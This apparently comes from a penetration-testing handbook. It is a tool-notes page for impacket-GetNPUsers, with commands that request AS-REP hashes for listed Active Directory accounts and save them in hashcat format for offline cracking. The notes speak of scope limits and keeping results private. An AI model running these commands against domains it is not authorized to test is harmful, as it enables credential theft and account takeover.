# impacket-GetNPUsers

[← Prev: impacket-dcomexec](../impacket-dcomexec/01-tool-notes.md) · [↑ Active Directory](../README.md) · [All tool categories](../../README.md) · [Next: impacket-GetUserSPNs →](../impacket-GetUserSPNs/01-tool-notes.md)

Category: ad

MANPAGE: NONE

Manual lookup: no local man page is expected; inspect the installed --help and the upstream documentation below.

Upstream documentation: [https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)

Canonical workflow: see [the command index](../../../04-command-index.md) and its stage sheet. Set TARGET, HOSTDIR, and other values from the in-scope host first.

## Common examples

```bash
# Inspect the installed Impacket options first.
impacket-GetNPUsers -h
# Use only a supplied/evidence-derived list and confirmed domain/DC.
impacket-GetNPUsers "$DOMAIN/" -dc-ip "$DC" -usersfile "$HOSTDIR/02-enumeration/credentials/users.txt" -no-pass -format hashcat -outputfile "$HOSTDIR/02-enumeration/credentials/asrep-hashes.txt"
# Check if any private output was produced before choosing the next step.
test -s "$HOSTDIR/02-enumeration/credentials/asrep-hashes.txt" && wc -l "$HOSTDIR/02-enumeration/credentials/asrep-hashes.txt"
```

This checks Kerberos pre-authentication behavior for listed accounts; a result is not a password. Keep names and hashes private. Do not expand the list beyond supported scope. If no output is returned, record `Tried / no result` and continue.

[← Prev: impacket-dcomexec](../impacket-dcomexec/01-tool-notes.md) · [↑ Active Directory](../README.md) · [All tool categories](../../README.md) · [Next: impacket-GetUserSPNs →](../impacket-GetUserSPNs/01-tool-notes.md)
